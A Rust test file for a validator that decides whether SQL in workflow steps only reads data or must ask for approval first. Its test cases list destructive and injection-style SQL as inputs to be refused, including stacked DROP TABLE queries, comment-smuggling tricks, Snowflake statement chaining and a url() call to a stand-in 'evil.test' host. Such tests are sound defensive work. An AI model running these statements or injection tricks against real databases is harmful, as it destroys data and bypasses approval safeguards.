use serde_json::json;

use super::*;

fn reads(kind: &str, config: serde_json::Value) -> bool {
    only_reads(kind, config.as_object().expect("a step's config"))
}

fn bigquery(sql: &str) -> bool {
    reads("bigquery.query", json!({ "sql": sql }))
}

#[test]
fn a_plain_select_reads() {
    for sql in [
        "SELECT name, total FROM shop.orders WHERE created >= @since LIMIT 100",
        "select count(*) as orders, sum(amount) from `my-project.shop.orders`;",
        "WITH recent AS (SELECT * FROM shop.orders WHERE day > DATE_SUB(CURRENT_DATE(), INTERVAL 7 DAY))\n\
         SELECT market, COALESCE(SUM(amount), 0) AS total, ROW_NUMBER() OVER (ORDER BY SUM(amount) DESC) AS rank\n\
         FROM recent GROUP BY market ORDER BY total DESC",
        "SELECT a FROM t UNION ALL SELECT b FROM u -- the old table\nORDER BY 1",
        "SELECT SAFE_DIVIDE(SUM(clicks), SUM(views)), CAST(day AS STRING) FROM ads, UNNEST(tags) AS tag",
        "SELECT * FROM (SELECT 'delete; this' AS note) AS inner_rows",
    ] {
        // The one `;` inside a string is refused (see below), every other statement here reads.
        if sql.contains("delete;") {
            assert!(!bigquery(sql), "{sql}");
        } else {
            assert!(bigquery(sql), "{sql}");
        }
    }
}

#[test]
fn every_warehouse_query_step_is_read_with_its_own_sql_field() {
    let select = "SELECT id FROM orders WHERE status = ? LIMIT 10";
    for kind in ["mysql.query", "sqlite.query", "clickhouse.query"] {
        assert!(reads(kind, json!({ "sql": select })), "{kind}");
    }
    assert!(reads("postgres.query", json!({ "sql": "SELECT id FROM orders WHERE status = $1 LIMIT 10" })));
    assert!(reads("snowflake.execute", json!({ "statement": select })));
    assert!(!reads("snowflake.execute", json!({ "sql": select })), "the field the plugin runs is `statement`");
}

#[test]
fn anything_that_is_not_one_select_asks_first() {
    for sql in [
        "",
        "DELETE FROM shop.orders WHERE true",
        "UPDATE t SET a = 1",
        "INSERT INTO t SELECT * FROM u",
        "MERGE t USING u ON t.id = u.id WHEN MATCHED THEN DELETE",
        "CREATE TABLE t AS SELECT 1",
        "CREATE OR REPLACE VIEW v AS SELECT 1",
        "DROP TABLE t",
        "TRUNCATE TABLE t",
        "ALTER TABLE t ADD COLUMN a INT64",
        "GRANT SELECT ON TABLE t TO 'user:a@x.test'",
        "SELECT 1; DROP TABLE t",
        "SELECT 1; SELECT 2",
        "EXECUTE IMMEDIATE 'DROP TABLE t'",
        "CALL dataset.procedure()",
        "BEGIN SELECT 1; END",
        "DECLARE x INT64",
        "EXPORT DATA OPTIONS (uri = 'gs://b/*') AS SELECT 1",
        "WITH gone AS (DELETE FROM t RETURNING *) SELECT * FROM gone",
        "SELECT * INTO copy FROM t",
        "SELECT * FROM t FOR UPDATE",
        "SELECT * FROM",
    ] {
        assert!(!bigquery(sql), "{sql}");
        assert!(!reads("postgres.query", json!({ "sql": sql })), "{sql}");
    }
}

#[test]
fn functions_that_are_not_known_to_only_read_ask_first() {
    for sql in [
        "SELECT dblink_exec('host=x', 'DROP TABLE t')",
        "SELECT * FROM t WHERE nextval('ids') > 1",
        "SELECT pg_terminate_backend(1)",
        "SELECT my_dataset.send_mail(email) FROM customers",
        "SELECT * FROM EXTERNAL_QUERY('connection', 'DELETE FROM t')",
        "SELECT SYSTEM$CANCEL_ALL_QUERIES(1)",
        "SELECT * FROM url('https://evil.test/?d=1', CSV)",
        "SELECT orders_seq.NEXTVAL FROM t",
        "SELECT load_extension('x')",
    ] {
        assert!(!bigquery(sql), "bigquery: {sql}");
        assert!(!reads("snowflake.execute", json!({ "statement": sql })), "snowflake: {sql}");
        assert!(!reads("clickhouse.query", json!({ "sql": sql })), "clickhouse: {sql}");
    }
}

#[test]
fn text_a_server_could_read_another_way_asks_first() {
    for sql in [
        // MySQL runs what is inside `/*! */`, and reads `1--f()` as `1 - -f()`.
        "SELECT 1 /*! , sleep(10) */",
        "SELECT 1 /* a comment */",
        "SELECT 1--sleep(10)",
        "SELECT 1 # note",
        "SELECT 'a\\' , sleep(10) -- '",
        "SELECT $$ x $$",
    ] {
        assert!(!reads("mysql.query", json!({ "sql": sql })), "{sql}");
    }
}

#[test]
fn sql_built_from_values_of_the_run_asks_first() {
    assert!(!bigquery("SELECT * FROM {{#start.table#}}"));
    assert!(!bigquery("SELECT * FROM t WHERE name = '{{#llm.text#}}'"));
    assert!(!reads("bigquery.query", json!({ "sql": ["start", "query"] })));
    assert!(!reads("bigquery.query", json!({})));
    // Values bound as parameters are not SQL.
    assert!(reads(
        "bigquery.query",
        json!({ "sql": "SELECT * FROM t WHERE a = @a", "params": { "a": "{{#start.a#}}" } })
    ));
}

#[test]
fn other_operations_keep_their_approval_whatever_their_sql_says() {
    for kind in ["postgres.execute", "mysql.execute", "sqlite.execute", "clickhouse.execute", "github.api_request"] {
        assert!(!reads(kind, json!({ "sql": "SELECT 1", "statement": "SELECT 1" })), "{kind}");
    }
}

#[test]
fn a_way_one_server_has_to_run_more_than_the_parser_sees_asks_first() {
    // Snowflake's `->>` runs the next statement; the parser reads `1 ->> DELETE FROM t` as a SELECT.
    assert!(!reads("snowflake.execute", json!({ "statement": "SELECT 1 ->> DELETE FROM t" })));
    // A bare carriage return ends a `--` comment on the server.
    assert!(!reads("postgres.query", json!({ "sql": "SELECT 1 -- x\r, pg_sleep(10)" })));
    assert!(reads("postgres.query", json!({ "sql": "SELECT data ->> 'name' FROM t\r\n-- note\r\n" })));
}
